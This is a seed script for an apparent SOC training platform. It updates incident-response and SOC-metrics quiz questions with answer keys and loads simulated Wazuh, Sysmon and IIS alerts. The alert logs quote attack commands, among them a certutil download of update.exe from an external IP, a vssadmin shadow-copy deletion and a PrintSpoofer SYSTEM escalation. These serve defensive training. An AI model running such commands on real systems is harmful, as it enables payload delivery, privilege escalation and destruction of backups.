'use strict';
const DB   = require('better-sqlite3');
const path = require('path');
const db   = new DB(path.join(__dirname, 'database/diaas.db'));
db.pragma('journal_mode = WAL');

// Safe column migrations
try { db.prepare(`ALTER TABLE labs ADD COLUMN reference TEXT`).run(); console.log('  ✓ Added labs.reference column'); } catch {}
try { db.prepare(`ALTER TABLE soc_alerts ADD COLUMN is_true_positive INTEGER DEFAULT 1`).run(); } catch {}

// Rewrite ir-frameworks questions as real incident scenarios
const irQ = [
  {order_index:1, question:'3am. You receive a P1 page. FINANCE-SRV-01 is actively being encrypted — 11,000 files renamed to .locked in 6 minutes. You confirm ransomware. According to NIST SP 800-61, what phase are you entering RIGHT NOW and what is your immediate priority?',
   options:'["A) Preparation — update the IR plan","B) Containment, Eradication, and Recovery — immediate priority is containing the spread","C) Post-Incident Activity — write the lessons learned","D) Detection and Analysis — keep analysing before acting"]',
   correct_answer:'B', hint:'You have already detected and confirmed ransomware. NIST phases flow in order. What comes after Detection and Analysis?',
   explanation:'Phase 3: Containment, Eradication, and Recovery. Detection and Analysis is complete. Immediate priority: isolate FINANCE-SRV-01 (pull network cable or VLAN block). Do not skip to eradication without containment — the ransomware may still be spreading to other servers. NIST groups these three together because they flow rapidly in major incidents.'},
  {order_index:2, question:'Post-incident review. The attack chain: phishing email → PowerShell → Cobalt Strike → DNS C2 → lateral movement → 14,000 files encrypted. Map this to the Kill Chain. At which stage could your SOC have intervened EARLIEST to stop everything that followed?',
   options:'["A) Actions on Objectives — when files were encrypting","B) Delivery — blocking the phishing email at the gateway stops the entire chain before any code runs","C) Installation — when Cobalt Strike deployed","D) C2 — blocking DNS tunneling"]',
   correct_answer:'B', hint:'Kill Chain: Recon→Weaponization→Delivery→Exploitation→Installation→C2→Actions. Earlier intervention = less damage.',
   explanation:'Delivery is the earliest viable intervention. A better email gateway (DMARC, attachment sandboxing) stops the chain at the very first stage before anything reaches the network. Each later stage costs more to defend: EDR for PowerShell, network monitoring for C2, microsegmentation for lateral movement. The Kill Chain teaches defenders to find the cheapest, earliest intervention point.'},
  {order_index:3, question:'CTI briefing: APT group UNC3886 uses spearphishing, deploys custom implants via DLL sideloading, uses compromised ISP infrastructure for C2, targets finance directors. Map all four Diamond Model nodes and explain what specific defensive action each node suggests.',
   options:'["A) Diamond Model only applies after an incident","B) Adversary=UNC3886, Capability=DLL sideloading+implants, Infrastructure=ISP C2, Victim=finance directors — each node drives a specific targeted defence","C) Diamond Model only covers adversary and victim","D) Diamond Model and Kill Chain are the same"]',
   correct_answer:'B', hint:'4 Diamond nodes: who is attacking, what tools/techniques, what infrastructure, who they target. Each node = a defensive action.',
   explanation:'Adversary=UNC3886 → subscribe to threat intel feed. Capability=DLL sideloading → hunt T1574.002 in Sysmon. Infrastructure=ISP C2 → monitor for unusual ISP-range connections. Victim=finance directors → add to high-risk group, enforce MFA, extra monitoring. The Diamond Model makes threat intel actionable — each node becomes a specific SIEM rule, hunt hypothesis, or control improvement.'},
  {order_index:4, question:'Six weeks after the ransomware. CEO asks why you scheduled a 2-hour lessons-learned meeting when everything is working again. What do you tell them, and which NIST phase is this?',
   options:'["A) Optional — skip if operations restored","B) Post-Incident Activity (NIST Phase 4) — identifies what failed, what worked, and produces specific improvements to prevent recurrence","C) Legal and compliance only","D) Only required for data breaches"]',
   correct_answer:'B', hint:'NIST Phase 4 happens after recovery. What tangible outputs should it produce?',
   explanation:'Post-Incident Activity is not optional. Outputs must include: updated SIEM rules (why was C2 detection slow?), updated playbooks (was containment process slow?), control improvements (what would have stopped the phish?), and metrics vs baseline. Without this phase the same incident recurs. The 2-hour meeting is the cheapest part of incident response — the alternative is paying for the same ransomware cleanup twice.'},
  {order_index:5, question:'Junior analyst: "We have NIST SP 800-61. Why do we also use the Kill Chain and Diamond Model — aren\'t they all the same?" What is the precise answer?',
   options:'["A) They are the same — pick whichever","B) Different purposes: NIST = what you DO during response (lifecycle). Kill Chain = how attackers operate stage-by-stage (attacker perspective). Diamond Model = who/what/where/why of intrusions (threat intel). Together they give a complete picture.","C) Kill Chain and Diamond Model are outdated","D) Diamond Model replaces NIST in modern SOCs"]',
   correct_answer:'B', hint:'Three frameworks — three different lenses. One is a response process, one is an attack model, one is a relationship map.',
   explanation:'NIST SP 800-61 = your response playbook (what do I do next?). Kill Chain = attacker playbook (what stage are they at, where can I intercept?). Diamond Model = intelligence framework (who is this adversary and what do they always use?). Real example during an active incident: NIST says contain; Kill Chain says they are at C2 so other hosts may be beaconing; Diamond Model says this APT always uses DNS C2 so check DNS logs. Three questions, three answers, three frameworks.'},
];
try {
  const irLab = db.prepare(`SELECT id FROM labs WHERE slug='ir-frameworks'`).get();
  if (irLab) {
    for (const q of irQ) {
      db.prepare(`UPDATE questions SET question=?, options=?, correct_answer=?, hint=?, explanation=?, points=25 WHERE lab_id=? AND order_index=?`)
        .run(q.question, q.options, q.correct_answer, q.hint, q.explanation, irLab.id, q.order_index);
    }
    console.log('  ✓ ir-frameworks questions updated to real incident scenarios');
  }
} catch(e) { console.warn('  ir-frameworks update skipped:', e.message); }


const socMetricsQ = [
  {order_index:1, points:20, difficulty:'beginner', answer_type:'choice',
   question:'You are the L1 analyst on morning shift. Your SIEM shows a brute-force alert fired at 08:47 for a server first compromised at 08:30. You acknowledge at 08:52 and the server is fully cleaned by 10:30. What is the MTTD?',
   options:'["A) 17 minutes — compromise (08:30) to first detection (08:47)","B) 5 minutes — alert fire to acknowledgement","C) 105 minutes — compromise to containment","D) 22 minutes — compromise to acknowledgement"]',
   correct_answer:'A',
   hint:'MTTD starts when the attacker first got in, ends when the SOC first detected the threat.',
   explanation:'MTTD = compromise (08:30) to detection (08:47) = 17 minutes. MTTA = 5 min (08:47 alert to 08:52 ack). MTTR = 120 min (08:30 to 10:30). Each metric measures a different phase. 17-minute MTTD is excellent for brute force.'},
  {order_index:2, points:20, difficulty:'beginner', answer_type:'choice',
   question:'Same incident. Alert fired at 08:47. You acknowledged at 08:52. Server cleaned by 10:30. What is the MTTA?',
   options:'["A) 17 minutes","B) 5 minutes — alert fire (08:47) to acknowledgement (08:52)","C) 103 minutes","D) 22 minutes"]',
   correct_answer:'B',
   hint:'MTTA starts when the alert fires in your SIEM — not when the attacker first got in.',
   explanation:'MTTA = alert fires (08:47) to analyst acknowledges (08:52) = 5 minutes. SLA targets for P1 alerts are typically 15 minutes. High MTTA usually means alert fatigue, understaffing, or poor shift handover.'},
  {order_index:3, points:20, difficulty:'beginner', answer_type:'choice',
   question:'Weekly report: 620 alerts fired. 93 confirmed real attacks. A junior analyst asks "Why bother tuning if we catch every real attack?" What is the correct answer?',
   options:'["A) We don\'t need to tune — 100% detection is all that matters","B) 85% false positive rate means analysts spend 85% of their time on noise — fatigue causes them to miss or rush the 15% that are real","C) False positives keep analysts sharp","D) Management only cares about detection rate"]',
   correct_answer:'B',
   hint:'620 - 93 = 527 false positives. 527/620 = 85% FP rate. What happens to an analyst who investigates 6 fake alerts for every real one?',
   explanation:'85% FP rate means analysts spend most of their shift on noise. Alert fatigue is real — analysts start auto-closing without proper investigation. This is how real attacks get missed. Tuning rules to reduce FP is one of the highest-value SOC activities because analyst attention is finite.'},
  {order_index:4, points:20, difficulty:'beginner', answer_type:'choice',
   question:'Reviewing last month\'s ransomware incident: attacker phishing initial access at 14:00 Tuesday. First Wazuh alert at 18:30. Contained at 22:00. Fully eradicated at 02:00 Wednesday. What was the dwell time?',
   options:'["A) 4.5 hours — first alert to containment","B) 12 hours — initial access (14:00 Tue) to full eradication (02:00 Wed)","C) 3.5 hours — containment to eradication","D) 8 hours — first alert to eradication"]',
   correct_answer:'B',
   hint:'Dwell time = total time attacker was inside your environment. Start from first access, end when completely gone.',
   explanation:'Dwell time = initial access (14:00 Tue) to full eradication (02:00 Wed) = 12 hours. MTTD = 4.5h. MTTR = 7.5h. Dwell time = MTTD + MTTR. Industry average dwell time is measured in days — 12 hours is actually good.'},
  {order_index:5, points:20, difficulty:'beginner', answer_type:'choice',
   question:'SLA: P1 alerts must be acknowledged within 15 minutes and resolved within 4 hours. Last month: average MTTA for P1s = 23 minutes, average MTTR = 3.5 hours. What do you report to management?',
   options:'["A) SLA fully met — MTTR is under 4 hours","B) SLA partially breached — MTTA exceeds the 15-minute target (23 min avg) even though MTTR meets the 4-hour target","C) Both SLAs missed","D) SLA irrelevant — only detection matters"]',
   correct_answer:'B',
   hint:'Check each metric against its specific SLA target independently.',
   explanation:'MTTA (23 min) breaches the 15-minute SLA. MTTR (3.5 hrs) meets the 4-hour target. Long MTTA usually indicates: analyst-to-alert ratio too high, shift coverage gaps, or alert fatigue on overnight P1s. Fix: auto-paging for P1s, better on-call escalation, or additional analyst coverage.'},
];
try {
  const smLab = db.prepare(`SELECT id FROM labs WHERE slug='soc-metrics'`).get();
  if (smLab) {
    for (const q of socMetricsQ) {
      db.prepare(`UPDATE questions SET question=?, options=?, correct_answer=?, hint=?, explanation=? WHERE lab_id=? AND order_index=?`)
        .run(q.question, q.options, q.correct_answer, q.hint, q.explanation, smLab.id, q.order_index);
    }
    console.log('  ✓ soc-metrics questions updated to real SOC shift scenarios');
  }
} catch(e) { console.warn('  soc-metrics update skipped:', e.message); }



// ALT-221 to ALT-230 — alerts for the 10 new SOC scenario labs
const newAlerts = [
  {id:'ALT-221',severity:'high',category:'Credential Access',title:'Kerberoasting — 847 TGS Ticket Requests in 90 Seconds',source:'Wazuh / Windows Security',host:'DC01.corp.local',src_ip:null,dst_ip:null,username:'svc_backup',process:null,event_id:4769,mitre_tactic:'Credential Access',mitre_technique:'T1558.003',status:'open',timestamp:'2024-06-10T02:19:14Z',description:'Domain controller detected 847 Kerberos TGS ticket requests from svc_backup in 90 seconds, all using RC4-HMAC encryption. Normal baseline for this account is 2-3 tickets per day.',raw_log:'EventID: 4769\nTimeCreated: 2024-06-10T02:19:14Z\nComputer: DC01.corp.local\nTargetUserName: svc_backup\nServiceName: mssql_prod/DB-01.corp.local\nTicketEncryptionType: 0x17 (RC4-HMAC)\nTicketOptions: 0x40810000\nClientAddress: 10.10.5.44\n\n[847 identical events within 90 seconds — threshold: 10 per hour]',iocs:'["svc_backup","RC4-HMAC (0x17)","10.10.5.44","847 TGS requests"]',timeline:'02:19:14 — First TGS request\n02:20:44 — 847th TGS request (90s window)\n02:20:45 — Wazuh frequency rule triggers',recommendations:'["Isolate source host 10.10.5.44","Reset svc_backup password immediately","Enable AES-only Kerberos on all service accounts","Audit all RC4-HMAC TGS requests in last 24h"]'},
  {id:'ALT-222',severity:'high',category:'Defense Evasion',title:'certutil.exe Downloading Payload from External IP',source:'Wazuh / Sysmon',host:'WS-DEV-07.corp.local',src_ip:'10.10.3.22',dst_ip:'185.220.101.47',username:'j.anderson',process:'certutil.exe',event_id:1,mitre_tactic:'Defense Evasion',mitre_technique:'T1105',status:'open',timestamp:'2024-06-11T14:33:07Z',description:'Sysmon Event 1 captured certutil.exe with -urlcache -split -f flag downloading a file from an external IP not in any known-good list.',raw_log:'EventID: 1 (Sysmon Process Create)\nTimeCreated: 2024-06-11T14:33:07Z\nComputer: WS-DEV-07.corp.local\nImage: C:\\Windows\\System32\\certutil.exe\nCommandLine: certutil.exe -urlcache -split -f http://185.220.101.47/update.exe C:\\Users\\j.anderson\\AppData\\Local\\Temp\\update.exe\nParentImage: C:\\Windows\\System32\\cmd.exe\nUser: CORP\\j.anderson\nHashes: MD5=9E107D9D372BB6826BD81D3542A419D8',iocs:'["certutil.exe -urlcache","185.220.101.47","update.exe","j.anderson","WS-DEV-07"]',timeline:'14:33:07 — certutil.exe spawned by cmd.exe\n14:33:09 — HTTP GET to 185.220.101.47/update.exe\n14:33:11 — 847KB file written to AppData\\Local\\Temp',recommendations:'["Isolate WS-DEV-07 immediately","Block 185.220.101.47 at firewall","Submit update.exe hash to VirusTotal","Check j.anderson browser history and email"]'},
  {id:'ALT-223',severity:'medium',category:'Reconnaissance',title:'Port Scan Detected from 10.10.0.50',source:'Suricata',host:'SIEM-01.corp.local',src_ip:'10.10.0.50',dst_ip:'10.10.0.0/24',username:null,process:null,event_id:null,mitre_tactic:'Discovery',mitre_technique:'T1046',status:'open',timestamp:'2024-06-12T09:15:22Z',description:'Suricata fired ET SCAN NMAP -sS window 1024 rule. Source 10.10.0.50 sent SYN packets to 245 hosts on ports 22, 80, 443, 445, 3389 within 60 seconds.',raw_log:'[1:2002910:6] ET SCAN NMAP -sS window 1024\n2024-06-12T09:15:22Z\nSRC: 10.10.0.50 -> DST: 10.10.0.0/24\nProto: TCP SYN (no ACK)\nPorts targeted: 22, 80, 443, 445, 3389\nPacket count: 1,225 in 60s\nRule: alert tcp any any -> $HOME_NET any (flags:S; window:1024; threshold: type both, track by_src, count 100, seconds 60;)',iocs:'["10.10.0.50","Nmap SYN scan signature","1225 SYN packets","60 second window"]',timeline:'09:15:22 — First SYN packet from 10.10.0.50\n09:16:22 — 1,225 SYN packets sent\n09:16:22 — Suricata threshold rule fires',recommendations:'["Check CMDB: is 10.10.0.50 a vulnerability scanner?","Confirm with IT team if scan was authorised","If unauthorised: isolate 10.10.0.50 and investigate"]'},
  {id:'ALT-224',severity:'critical',category:'Impact',title:'Active Ransomware — 14,000 Files Encrypted in 8 Minutes',source:'Wazuh / FIM',host:'FINANCE-SRV-01.corp.local',src_ip:null,dst_ip:null,username:'svc_backup',process:'svchost_upd.exe',event_id:null,mitre_tactic:'Impact',mitre_technique:'T1486',status:'open',timestamp:'2024-06-13T03:12:44Z',description:'Wazuh FIM detected 14,000 file rename events in 8 minutes on FINANCE-SRV-01. All renamed files match pattern *.locked. Suspicious process svchost_upd.exe running from C:\\Users\\Public.',raw_log:'[Wazuh FIM Alert — Frequency Rule]\nTimeCreated: 2024-06-13T03:12:44Z\nComputer: FINANCE-SRV-01.corp.local\nEventCount: 14,000 in 480 seconds (29.2/sec)\nPattern: *.xlsx -> *.xlsx.locked, *.pdf -> *.pdf.locked\nProcess: C:\\Users\\Public\\svchost_upd.exe (PID 4821)\nParentProcess: C:\\Windows\\System32\\cmd.exe\nNetworkConnections: svchost_upd.exe -> 91.215.153.44:443 (active)\nShadowCopy: vssadmin delete shadows /all /quiet (Event 4688 at 03:12:39)',iocs:'["svchost_upd.exe","*.locked extension","91.215.153.44","vssadmin delete shadows","C:\\\\Users\\\\Public"]',timeline:'03:12:39 — vssadmin deletes shadow copies\n03:12:44 — First file renamed to .locked\n03:20:44 — 14,000 files renamed\n03:20:45 — Wazuh FIM frequency rule fires',recommendations:'["IMMEDIATELY: Disconnect FINANCE-SRV-01 from network (pull cable or VLAN block)","Do NOT reboot — volatile evidence in RAM","Identify all network shares FINANCE-SRV-01 had access to","Check if encryption spread to other hosts","Preserve svchost_upd.exe for forensic analysis"]'},
  {id:'ALT-225',severity:'critical',category:'Initial Access',title:'CVE-2021-26855 ProxyLogon — Exchange SSRF Exploitation Attempt',source:'Wazuh / IIS Logs',host:'EXCHANGE-01.corp.local',src_ip:'45.153.160.140',dst_ip:'192.168.1.10',username:null,process:null,event_id:null,mitre_tactic:'Initial Access',mitre_technique:'T1190',status:'open',timestamp:'2024-06-14T11:44:22Z',description:'IIS logs show HTTP request matching CVE-2021-26855 ProxyLogon exploitation pattern. Request path contains /ews/exchange.asmx with X-BEResource cookie manipulation targeting internal backend.',raw_log:'IIS Log Entry:\n2024-06-14 11:44:22 45.153.160.140 POST /ews/exchange.asmx 443\nX-BEResource: Admin@corp.local:444/EWS/exchange.asmx?~corpinternal\nX-AnonResource-Backend: localhost/ecp/default.aspx?~3\nUser-Agent: python-requests/2.26.0\nHTTP Status: 200\nBytes: 8,432\n\n[Subsequent requests at 11:44:23-11:44:31 show webshell write pattern]',iocs:'["45.153.160.140","X-BEResource header manipulation","/ecp/default.aspx","python-requests","ProxyLogon pattern"]',timeline:'11:44:22 — SSRF request to /ews/exchange.asmx\n11:44:23 — ECP endpoint access\n11:44:28 — File write to C:\\inetpub\\wwwroot\\aspnet_client\\\n11:44:31 — Webshell confirmed (HTTP 200 on .aspx)',recommendations:'["Isolate EXCHANGE-01 immediately","Check for new .aspx files in C:\\\\inetpub\\\\wwwroot\\\\aspnet_client","Apply Exchange CU if not patched","Block 45.153.160.140 at perimeter firewall","Review all OWA/EWS access from external IPs"]'},
  {id:'ALT-226',severity:'medium',category:'Credential Access',title:'140 Failed Logons — svc_jenkins Service Account',source:'Wazuh / Windows Security',host:'BUILD-SRV-01.corp.local',src_ip:'10.10.8.15',dst_ip:null,username:'svc_jenkins',process:null,event_id:4625,mitre_tactic:'Credential Access',mitre_technique:'T1110.001',status:'open',timestamp:'2024-06-15T08:03:15Z',description:'140 EventID 4625 failures for svc_jenkins from build server 10.10.8.15 within 90 seconds. svc_jenkins is a CI/CD pipeline service account. IT team performed password rotation yesterday.',raw_log:'EventID: 4625 (x140)\nTimeCreated: 2024-06-15T08:03:15Z to 08:04:45Z\nComputer: BUILD-SRV-01.corp.local\nSubjectUserName: svc_jenkins\nFailureReason: Unknown username or bad password\nLogonType: 3 (Network)\nCallerProcessName: java.exe\nWorkstationName: BUILD-SRV-01\nSourceNetworkAddress: 10.10.8.15\n\n[IT ticket #8821: svc_jenkins password rotated at 07:55 — Jenkins config update pending]',iocs:'["svc_jenkins","140 failures in 90s","10.10.8.15","EventID 4625","Logon Type 3"]',timeline:'07:55:00 — IT rotated svc_jenkins password (ticket #8821)\n08:03:15 — Jenkins pipeline runs, old password in config\n08:03:15 to 08:04:45 — 140 failed auth attempts\n08:04:45 — Wazuh brute force threshold fires',recommendations:'["Cross-reference IT ticket #8821 for password rotation","If rotation confirmed: update Jenkins config with new credentials","If no change request exists: treat as real brute force — isolate BUILD-SRV-01","Check if any 4624 success events follow the failures"]'},
  {id:'ALT-227',severity:'critical',category:'Privilege Escalation',title:'PrintSpoofer — IIS AppPool Escalated to SYSTEM',source:'Wazuh / Sysmon',host:'WEB-SRV-02.corp.local',src_ip:null,dst_ip:null,username:'IIS APPPOOL\\DefaultAppPool',process:'spoolsv.exe',event_id:1,mitre_tactic:'Privilege Escalation',mitre_technique:'T1068',status:'open',timestamp:'2024-06-16T16:28:33Z',description:'Sysmon Event 1 shows PrintSpoofer64.exe spawning cmd.exe as SYSTEM from IIS AppPool context. LSASS access (Event 10) followed 4 seconds later.',raw_log:'EventID: 1 (Sysmon Process Create)\nTimeCreated: 2024-06-16T16:28:33Z\nImage: C:\\Windows\\Temp\\PrintSpoofer64.exe\nCommandLine: PrintSpoofer64.exe -i -c cmd.exe\nParentImage: C:\\Windows\\System32\\inetsrv\\w3wp.exe\nUser: IIS APPPOOL\\DefaultAppPool\nIntegrityLevel: System\n\nEventID: 1 (4 seconds later)\nImage: C:\\Windows\\System32\\cmd.exe\nUser: NT AUTHORITY\\SYSTEM\nParentImage: C:\\Windows\\Temp\\PrintSpoofer64.exe\n\nEventID: 10 (Sysmon Process Access — 8 seconds later)\nSourceImage: C:\\Windows\\System32\\cmd.exe -> lsass.exe\nGrantedAccess: 0x1410',iocs:'["PrintSpoofer64.exe","C:\\\\Windows\\\\Temp","IIS APPPOOL\\\\DefaultAppPool","SYSTEM shell","lsass access 0x1410"]',timeline:'16:28:33 — PrintSpoofer64.exe executed under IIS AppPool\n16:28:33 — cmd.exe spawned as SYSTEM\n16:28:41 — lsass.exe accessed with 0x1410\n16:28:42 — Wazuh fires on SYSTEM process chain',recommendations:'["Isolate WEB-SRV-02 immediately","Investigate how PrintSpoofer64.exe arrived in C:\\\\Windows\\\\Temp","Check IIS logs for webshell upload preceding this","Dump and analyse lsass — credentials likely extracted","Review all outbound connections from WEB-SRV-02 last 30 min"]'},
  {id:'ALT-228',severity:'high',category:'Exfiltration',title:'4.2 GB Downloaded from SharePoint — Resigned Employee',source:'Microsoft 365 / Azure AD Logs',host:'CLOUD-M365',src_ip:null,dst_ip:null,username:'sarah.chen@corp.com',process:null,event_id:null,mitre_tactic:'Exfiltration',mitre_technique:'T1567.002',status:'open',timestamp:'2024-06-17T09:11:04Z',description:'Azure AD logs show sarah.chen downloaded 4.2 GB from SharePoint in 3 hours on the same day her resignation was accepted. Normal daily download for this user is under 50 MB.',raw_log:'Azure AD Unified Audit Log:\nTimeCreated: 2024-06-17T09:11:04Z to 12:44:33Z\nOperation: FileDownloaded (x2,847 events)\nUser: sarah.chen@corp.com\nIPAddress: 90.194.5.221 (residential ISP, geo: London)\nSiteUrl: https://corp.sharepoint.com/sites/Finance\nItemType: File\nTotalBytes: 4,472,334,122 (4.2 GB)\n\nHR System note: Resignation accepted 2024-06-17T08:45:00Z\nAccess revocation scheduled: 2024-06-24T17:00:00Z (1-week notice period)',iocs:'["sarah.chen@corp.com","4.2 GB download","90.194.5.221","resignation date match","SharePoint /Finance"]',timeline:'08:45:00 — Resignation accepted by HR\n09:11:04 — SharePoint download activity begins\n09:11 to 12:44 — 2,847 files downloaded (4.2 GB)\n13:00:00 — DLP alert triggers on volume threshold',recommendations:'["Do NOT immediately revoke access — legal and HR must be involved","Log preserve: all SharePoint audit logs for sarah.chen last 30 days","Notify Legal and HR before any action","Determine if downloaded files included PII, IP, or regulated data","Follow insider threat playbook — this may be a civil/legal matter not a security incident"]'},
  {id:'ALT-229',severity:'critical',category:'Command and Control',title:'SolarWinds Orion — SUNBURST Backdoor C2 Beacon',source:'Zeek / DNS Logs',host:'MGMT-SRV-01.corp.local',src_ip:'10.10.1.5',dst_ip:null,username:null,process:'SolarWinds.BusinessLayerHost.exe',event_id:null,mitre_tactic:'Command and Control',mitre_technique:'T1071.004',status:'open',timestamp:'2024-06-18T22:03:11Z',description:'Zeek DNS logs show MGMT-SRV-01 making encoded DNS queries to avsvmcloud.com subdomains every 60 seconds for 14 days. SUNBURST backdoor signature confirmed in SolarWinds Orion DLL.',raw_log:'Zeek dns.log (sample — 20,160 similar entries over 14 days):\n2024-06-18T22:03:11Z MGMT-SRV-01 -> 8.8.8.8\nQuery: r8stkst6b2mbtm4g2mbtm4g2mbtm4g2.avsvmcloud.com\nType: A\nAnswer: 20.140.0.1\n\n[Domain avsvmcloud.com is the SUNBURST C2 infrastructure]\n[Encoded subdomain contains hostname+domain info]\n[SolarWinds.BusinessLayerHost.exe PID 2048 initiating queries]\n\nFile hash: SolarWinds.Orion.Core.BusinessLayer.dll\nSHA256: d0d626deb3f9484e649294a8dfa814c5568f846d5aa02d4cdad5d041a29d5600\nVirusTotal: 58/72 — SUNBURST',iocs:'["avsvmcloud.com","d0d626deb3f9484e649294a8dfa814c5568f846d5aa02d4cdad5d041a29d5600","SolarWinds.BusinessLayerHost.exe","20,160 DNS queries over 14 days","SUNBURST"]',timeline:'14 days prior — SUNBURST DLL deployed via SolarWinds update\nEvery 60 seconds — Encoded DNS beacon to avsvmcloud.com\n2024-06-18T22:03:11Z — Zeek anomaly rule fires on beacon interval',recommendations:'["Isolate MGMT-SRV-01 immediately — assume full compromise","Block avsvmcloud.com at DNS resolver and firewall","Preserve disk image — do NOT clean without forensic copy","Check all systems with SolarWinds Orion — compare DLL hashes","This is likely a nation-state APT — follow major incident playbook","Notify CISO and Legal immediately"]'},
  {id:'ALT-230',severity:'low',category:'Lateral Movement',title:'SSH Connection from DevOps Engineer to AWS EC2',source:'Firewall / Palo Alto',host:'FIREWALL-01',src_ip:'10.10.12.44',dst_ip:'18.185.22.99',username:null,process:null,event_id:null,mitre_tactic:'Lateral Movement',mitre_technique:'T1021.004',status:'open',timestamp:'2024-06-19T14:22:08Z',description:'Palo Alto firewall logged an outbound SSH connection from internal workstation 10.10.12.44 to external IP 18.185.22.99 on port 22. External IP resolves to ec2-18-185-22-99.eu-west-1.compute.amazonaws.com.',raw_log:'Palo Alto Firewall Log:\nTimeCreated: 2024-06-19T14:22:08Z\nAction: Allow (rule: Outbound-Internet)\nProto: TCP\nSrcIP: 10.10.12.44 SrcPort: 52341\nDstIP: 18.185.22.99 DstPort: 22\nApplication: ssh\nUser: CORP\\d.mitchell\nSessionDuration: 1,847 seconds (30 min)\nBytesIn: 44,220 BytesOut: 1,204,880\n\nDNS resolution: 18.185.22.99 -> ec2-18-185-22-99.eu-west-1.compute.amazonaws.com\nCMDB lookup: 18.185.22.99 -> "corp-staging-web-02" (registered asset, owner: DevOps team)\nChange ticket: CHG-4491 — "Deploy v2.3.1 to staging" — approved 2024-06-19, assignee: d.mitchell',iocs:'["10.10.12.44","18.185.22.99","d.mitchell","SSH port 22","ec2 amazonaws.com"]',timeline:'14:22:08 — SSH connection initiated by d.mitchell\n14:22:08 to 14:52:55 — 30-minute session\n14:22:08 — Firewall logs the connection (allowed by policy)',recommendations:'["Check CMDB: confirm 18.185.22.99 is a registered corp asset","Check change management: confirm CHG-4491 authorises this activity","If both confirmed: close as false positive","If no CMDB match or no change ticket: escalate — treat as suspicious lateral movement"]'},
];

// Upsert, never INSERT OR REPLACE: REPLACE deletes the existing row first, and
// that implicit DELETE cascades away every trainee's alert_closures,
// user_alert_state and incidents for the alert. DO UPDATE edits in place.
// `status` is deliberately not updated — an analyst's queue state is per-user
// and the global column is only a seed default.
const insertAlert = db.prepare(`INSERT INTO soc_alerts
  (id,severity,category,title,source,host,src_ip,dst_ip,username,process,
   event_id,mitre_tactic,mitre_technique,status,timestamp,description,
   raw_log,iocs,timeline,recommendations)
  VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)
  ON CONFLICT(id) DO UPDATE SET
    severity=excluded.severity, category=excluded.category, title=excluded.title,
    source=excluded.source, host=excluded.host, src_ip=excluded.src_ip,
    dst_ip=excluded.dst_ip, username=excluded.username, process=excluded.process,
    event_id=excluded.event_id, mitre_tactic=excluded.mitre_tactic,
    mitre_technique=excluded.mitre_technique, timestamp=excluded.timestamp,
    description=excluded.description, raw_log=excluded.raw_log, iocs=excluded.iocs,
    timeline=excluded.timeline, recommendations=excluded.recommendations`);
const tx = db.transaction(() => {
  for (const a of newAlerts) {
    insertAlert.run(a.id,a.severity,a.category,a.title,a.source,a.host,
      a.src_ip,a.dst_ip,a.username||null,a.process||null,a.event_id||null,
      a.mitre_tactic,a.mitre_technique,a.status||'open',a.timestamp,
      a.description,a.raw_log,a.iocs,a.timeline,a.recommendations);
  }
});
tx();
console.log(`  ✓ Synced ${newAlerts.length} new SOC alerts (ALT-221 to ALT-230)`);
normalizeAlertPresentationLabels();

function normalizeAlertPresentationLabels() {
  const updates = [
    ['ALT-015', null, null, null, 0],
    ['ALT-060', null, 'CloudTrail — Automated CI/CD S3 Bucket Policy Update', null, 0],
    ['ALT-100', 'Endpoint Health', 'Windows Defender Scheduled Scan High CPU (MpCmdRun.exe)', 'Endpoint Activity', 0],
    ['ALT-110', 'Identity Monitoring', 'Monitoring Service Account — Azure AD UserRead Baseline Spike', 'Cloud Audit', 0],
    ['ALT-120', 'Vulnerability Management', 'Approved Nessus Scan from 80.82.77.33', 'Discovery', 0],
    ['ALT-130', 'Backup Operations', 'Veeam Backup Access to ADMIN$ During Scheduled Window', 'Authorised Administration', 0],
    ['ALT-160', 'Backup Operations', 'Veeam Backup ADMIN$ Access During Recovery Window', 'Authorised Administration', 0],
    ['ALT-161', 'Network Change', 'IT Admin Firewall Rule Added for Approved AppService Change', 'Authorised Administration', 0],
    ['ALT-162', 'Authentication', 'Developer RDP Retry Followed by Successful Login', 'User Activity', 0],
    ['ALT-163', 'Reconnaissance', 'Known Internet Scanner Probed Public API Port', 'Internet Background Noise', 0],
    ['ALT-164', 'Cloud / IAM', 'IAM Password Policy Hardened by Security Admin', 'Security Hardening', 0],
    ['ALT-165', 'Network / DNS', 'Windows Update Queried External Resolver', 'Endpoint Configuration', 0],
    ['ALT-166', 'Network / HTTP', 'Internal CORS Preflight Request to API Service', 'Application Traffic', 0],
    ['ALT-167', 'Data Transfer', 'SharePoint Finance Report Download by Employee', 'Business Activity', 0],
    ['ALT-168', 'Remote Access', 'SSH Key Login from Approved Admin Jump Server', 'Authorised Administration', 0],
    ['ALT-169', 'Email Security', 'Newsletter Confirmation Email from SecurityWeekly', 'Email Classification', 0],
    ['ALT-170', 'Cloud / Compute', 'EC2 Auto-Scaling RunInstances Event for Production API', 'Cloud Automation', 0],
    ['ALT-171', 'File Services', 'DFS File Sync Between File Servers', 'Business Activity', 0],
    ['ALT-172', 'Linux Operations', 'Nightly Backup Cron Job Added After Approved Change', 'Authorised Administration', 0],
    ['ALT-173', 'Database Operations', 'MSSQL ETL Stored Procedure Spawned Command Wrapper', 'Business Activity', 0],
    ['ALT-174', 'Availability Monitoring', 'Load Balancer Health Checks Triggered Packet Rate Alert', 'Service Monitoring', 0],
    ['ALT-175', 'Linux Authentication', 'Developer Sudo Retry Followed by Successful Command', 'User Activity', 0],
    ['ALT-176', 'Cloud / S3', 'S3 Bucket Versioning Enabled During Hardening Sprint', 'Security Hardening', 0],
    ['ALT-177', 'External Monitoring', 'UptimeRobot Health Check to Production API', 'Service Monitoring', 0],
    ['ALT-178', 'Database Operations', 'HR Onboarding Portal Created Employee Database Account', 'Business Activity', 0],
    ['ALT-179', 'Email Security', 'Internal Password Reset Email from IDM System', 'Business Activity', 0],
    ['ALT-180', 'Network / DNS', 'Consul Service Discovery DNS Query Burst', 'Service Discovery', 0],
    ['ALT-200', 'Authorised Activity', 'CAPSTONE — Authorised Penetration Test by Cobalt Security Ltd. (Verify Scope)', 'Authorised Activity', 0],
    ['ALT-223', 'Vulnerability Management', null, 'Discovery', 0],
    ['ALT-226', 'CI/CD Operations', null, 'Credential Access', 0],
    ['ALT-230', 'Cloud Access', null, 'Lateral Movement', 0],
  ];
  const stmt = db.prepare(`
    UPDATE soc_alerts
       SET category=COALESCE(?, category),
           title=COALESCE(?, title),
           mitre_tactic=COALESCE(?, mitre_tactic),
           is_true_positive=?
     WHERE id=?
  `);
